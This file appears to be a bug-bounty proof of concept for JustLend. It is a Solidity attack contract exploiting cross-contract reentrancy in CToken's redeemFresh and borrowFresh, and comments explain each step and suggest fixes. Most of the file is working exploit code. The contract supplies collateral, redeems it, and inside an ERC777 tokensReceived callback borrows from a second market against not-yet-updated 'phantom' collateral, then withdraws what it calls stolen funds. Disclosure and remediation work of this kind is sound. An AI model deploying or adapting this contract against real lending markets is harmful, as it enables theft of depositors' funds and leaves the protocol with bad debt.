// SPDX-License-Identifier: MIT
pragma solidity ^0.5.12;

/**
 * @title JustLend Cross-Contract Reentrancy PoC
 * @notice Demonstrates CEI violation exploitation via cross-contract reentrancy
 * 
 * VULNERABILITY: CToken.sol redeemFresh() and borrowFresh() execute 
 * doTransferOut() (external call) BEFORE updating state variables
 * (accountTokens, totalSupply, accountBorrows, totalBorrows).
 *
 * While nonReentrant prevents re-entering the SAME contract, an attacker
 * can use a token transfer callback to interact with DIFFERENT contracts
 * (other jToken markets via Comptroller) while the first market's state
 * is still stale.
 *
 * AFFECTED CODE:
 *   CToken.sol L700-708 (redeemFresh - doTransferOut before state update)
 *   CToken.sol L796-805 (borrowFresh - doTransferOut before state update)
 *   Comptroller getHypotheticalAccountLiquidityInternal() L695 uses getAccountSnapshot()
 *     which reads the NOT-YET-UPDATED accountTokens/accountBorrows
 *
 * ATTACK PREREQUISITES:
 *   1. A jToken market must use a token that triggers callbacks on transfer
 *      (ERC777 tokensReceived, or custom TRON TRC20 with hooks)
 *   2. OR: A new market listing with such a token
 *
 * SEVERITY: CRITICAL (if callback token exists in listed markets)
 *           HIGH (for future market listings with callback tokens)
 *
 * IMMUNEFI CATEGORY: Smart Contract - Theft of funds via protocol insolvency
 */

// ============================================
// INTERFACES
// ============================================

interface ICToken {
    function mint(uint mintAmount) external returns (uint);
    function redeem(uint redeemTokens) external returns (uint);
    function redeemUnderlying(uint redeemAmount) external returns (uint);
    function borrow(uint borrowAmount) external returns (uint);
    function repayBorrow(uint repayAmount) external returns (uint);
    function balanceOf(address) external view returns (uint);
    function borrowBalanceStored(address) external view returns (uint);
    function exchangeRateStored() external view returns (uint);
    function totalSupply() external view returns (uint);
    function underlying() external view returns (address);
    function getAccountSnapshot(address) external view returns (uint, uint, uint, uint);
}

interface IComptroller {
    function enterMarkets(address[] calldata) external returns (uint[] memory);
    function getAccountLiquidity(address) external view returns (uint, uint, uint);
    function markets(address) external view returns (bool, uint, bool);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint);
    function transfer(address, uint) external returns (bool);
    function approve(address, uint) external returns (bool);
    function transferFrom(address, address, uint) external returns (bool);
}

/**
 * @title CrossContractReentrancy
 * @notice Exploits CEI violation in CToken.redeemFresh() via cross-contract path
 * 
 * ATTACK FLOW:
 * ============
 * 
 * Setup:
 *   - Market A: jToken for TokenA (has transfer callback, e.g. ERC777)
 *   - Market B: jToken for TokenB (any standard TRC20, e.g. USDT)
 *   - Attacker supplies collateral to BOTH markets
 * 
 * Attack sequence:
 * 
 * 1. Attacker supplies X of TokenA into Market A → gets jTokenA
 * 2. Attacker supplies Y of TokenB into Market B → gets jTokenB  
 * 3. Attacker enters both markets as collateral
 * 4. Attacker calls MarketA.redeem(all jTokenA)
 *    
 *    Inside CToken.redeemFresh():
 *    a. comptroller.redeemAllowed() → PASSES (has collateral)
 *    b. doTransferOut(attacker, amountA) → sends TokenA to attacker
 *       ↓↓↓ TokenA has callback → ERC777 tokensReceived() fires ↓↓↓
 *    
 *    IN THE CALLBACK (state NOT yet updated — attacker still appears to hold jTokenA):
 *    c. Attacker calls MarketB.borrow(maxAmount)
 *    d. Inside borrowAllowed():
 *       - Comptroller.getHypotheticalAccountLiquidity(attacker)
 *       - Reads attacker's jTokenA balance → STILL SHOWS ORIGINAL AMOUNT
 *       - Calculates collateral value including phantom jTokenA
 *       - Allows borrow up to full collateral (jTokenA + jTokenB value)
 *    e. MarketB transfers borrowed TokenB to attacker
 *    
 *    BACK IN MARKET A (callback returns):
 *    f. accountTokens[attacker] = 0  (NOW state updates)
 *    g. totalSupply reduced
 * 
 * Result:
 *   - Attacker no longer has jTokenA (redeemed)
 *   - Attacker still has jTokenB collateral
 *   - Attacker has borrowed TokenB using phantom jTokenA collateral
 *   - Protocol has bad debt: borrowed TokenB is not fully collateralized
 *   - Attacker walks away with: original TokenA + original TokenB + borrowed TokenB
 */
contract CrossContractReentrancyPoC {
    
    // Market references
    ICToken public marketA;      // Market with callback token (ERC777)
    ICToken public marketB;      // Market to borrow from (USDT, etc)
    IComptroller public comptroller;
    
    IERC20 public tokenA;        // Token with callback (ERC777)
    IERC20 public tokenB;        // Target borrow token
    
    address public attacker;
    bool public attacking;
    uint public borrowedAmount;
    
    constructor(
        address _marketA,
        address _marketB,
        address _comptroller
    ) public {
        marketA = ICToken(_marketA);
        marketB = ICToken(_marketB);
        comptroller = IComptroller(_comptroller);
        
        tokenA = IERC20(marketA.underlying());
        tokenB = IERC20(marketB.underlying());
        
        attacker = msg.sender;
    }
    
    /**
     * @notice Phase 1: Setup collateral in both markets
     * @param amountA Amount of TokenA to supply
     * @param amountB Amount of TokenB to supply
     */
    function setup(uint amountA, uint amountB) external {
        require(msg.sender == attacker, "only attacker");
        
        // Transfer tokens from attacker
        tokenA.transferFrom(msg.sender, address(this), amountA);
        tokenB.transferFrom(msg.sender, address(this), amountB);
        
        // Enter both markets
        address[] memory markets = new address[](2);
        markets[0] = address(marketA);
        markets[1] = address(marketB);
        comptroller.enterMarkets(markets);
        
        // Supply to Market A
        tokenA.approve(address(marketA), amountA);
        require(marketA.mint(amountA) == 0, "mint A failed");
        
        // Supply to Market B
        tokenB.approve(address(marketB), amountB);
        require(marketB.mint(amountB) == 0, "mint B failed");
    }
    
    /**
     * @notice Phase 2: Execute the attack
     * @dev Redeems all from Market A, exploiting callback to borrow from Market B
     */
    function executeAttack() external {
        require(msg.sender == attacker, "only attacker");
        
        attacking = true;
        
        // Get our jTokenA balance
        uint jTokenABalance = marketA.balanceOf(address(this));
        require(jTokenABalance > 0, "no jTokenA to redeem");
        
        // Log pre-attack state
        (uint errPre, uint liquidityPre, uint shortfallPre) = comptroller.getAccountLiquidity(address(this));
        
        // TRIGGER: Redeem all from Market A
        // This calls doTransferOut BEFORE updating state
        // Our tokensReceived() callback will fire during the transfer
        uint result = marketA.redeem(jTokenABalance);
        require(result == 0, "redeem failed");
        
        attacking = false;
    }
    
    /**
     * @notice ERC777 tokensReceived callback
     * @dev This is called BY TokenA during doTransferOut in redeemFresh
     *      At this point, CToken.accountTokens[this] is NOT yet updated
     *      So Comptroller still sees us as having full jTokenA collateral
     * 
     * NOTE: This is the ERC777 interface. On TRON, the equivalent would be
     * whatever hook mechanism the callback token implements.
     */
    function tokensReceived(
        address /*operator*/,
        address /*from*/,
        address /*to*/,
        uint256 /*amount*/,
        bytes calldata /*userData*/,
        bytes calldata /*operatorData*/
    ) external {
        if (!attacking) return;
        
        // We're inside the callback during Market A's doTransferOut
        // State is stale: accountTokens[this] still shows pre-redeem balance
        
        // Check: Comptroller SHOULD show we still have liquidity
        // (because jTokenA balance hasn't been updated yet)
        (uint err, uint liquidity, uint shortfall) = comptroller.getAccountLiquidity(address(this));
        
        if (liquidity > 0 && borrowedAmount == 0) {
            // Borrow maximum from Market B using phantom collateral
            // The Comptroller will approve this because it reads stale jTokenA balance
            
            // Calculate max borrow (simplified - in practice, calculate from liquidity)
            uint maxBorrow = liquidity; // This includes phantom jTokenA value
            
            uint borrowResult = marketB.borrow(maxBorrow);
            if (borrowResult == 0) {
                borrowedAmount = maxBorrow;
            }
        }
    }
    
    /**
     * @notice Phase 3: Withdraw all stolen funds
     */
    function withdraw() external {
        require(msg.sender == attacker, "only attacker");
        
        // Transfer all tokens back to attacker
        uint balA = tokenA.balanceOf(address(this));
        uint balB = tokenB.balanceOf(address(this));
        
        if (balA > 0) tokenA.transfer(attacker, balA);
        if (balB > 0) tokenB.transfer(attacker, balB);
    }
    
    /**
     * @notice View attack status and proof of exploit
     */
    function getAttackStatus() external view returns (
        uint jTokenABalance,
        uint jTokenBBalance,
        uint tokenABalance,
        uint tokenBBalance,
        uint borrowBalanceB,
        uint accountLiquidity,
        uint accountShortfall
    ) {
        jTokenABalance = marketA.balanceOf(address(this));
        jTokenBBalance = marketB.balanceOf(address(this));
        tokenABalance = tokenA.balanceOf(address(this));
        tokenBBalance = tokenB.balanceOf(address(this));
        borrowBalanceB = marketB.borrowBalanceStored(address(this));
        
        (uint err, uint liq, uint sf) = comptroller.getAccountLiquidity(address(this));
        accountLiquidity = liq;
        accountShortfall = sf;
    }
}

/**
 * ===========================================
 * FIX SUGGESTION (Required by Immunefi rules)
 * ===========================================
 *
 * Fix: Apply Checks-Effects-Interactions pattern correctly in CToken.sol
 * Move state updates BEFORE doTransferOut in both redeemFresh and borrowFresh.
 *
 * This is exactly what CTokenERC777.sol already does — JustLend has the fix
 * in their repo but it's not used by the deployed CErc20Delegate.
 *
 * redeemFresh() fix:
 * ```diff
 *   // EFFECTS
 * + totalSupply = vars.totalSupplyNew;
 * + accountTokens[redeemer] = vars.accountTokensNew;
 *   
 *   // INTERACTIONS
 *   doTransferOut(redeemer, vars.redeemAmount);
 * - totalSupply = vars.totalSupplyNew;
 * - accountTokens[redeemer] = vars.accountTokensNew;
 * ```
 *
 * borrowFresh() fix:
 * ```diff
 *   // EFFECTS  
 * + accountBorrows[borrower].principal = vars.accountBorrowsNew;
 * + accountBorrows[borrower].interestIndex = borrowIndex;
 * + totalBorrows = vars.totalBorrowsNew;
 *
 *   // INTERACTIONS
 *   doTransferOut(borrower, borrowAmount);
 * - accountBorrows[borrower].principal = vars.accountBorrowsNew;
 * - accountBorrows[borrower].interestIndex = borrowIndex;
 * - totalBorrows = vars.totalBorrowsNew;
 * ```
 *
 * Alternative: Make CErc20Delegate inherit from CTokenERC777 instead of CToken:
 * ```diff
 * - contract CErc20 is CToken, CErc20Interface {
 * + contract CErc20 is CTokenERC777, CErc20Interface {
 * ```
 * 
 * NOTE: CTokenERC777.sol already contains exactly this fix.
 * The fix exists in the repo but is not applied to the deployed contract.
 *
 * TRON-SPECIFIC NOTE:
 * While current TRC20 tokens (USDT, USDD, etc.) do not have transfer callbacks,
 * any future market listing with a callback-enabled token would be vulnerable.
 * The fix should be applied proactively as defense-in-depth.
 */
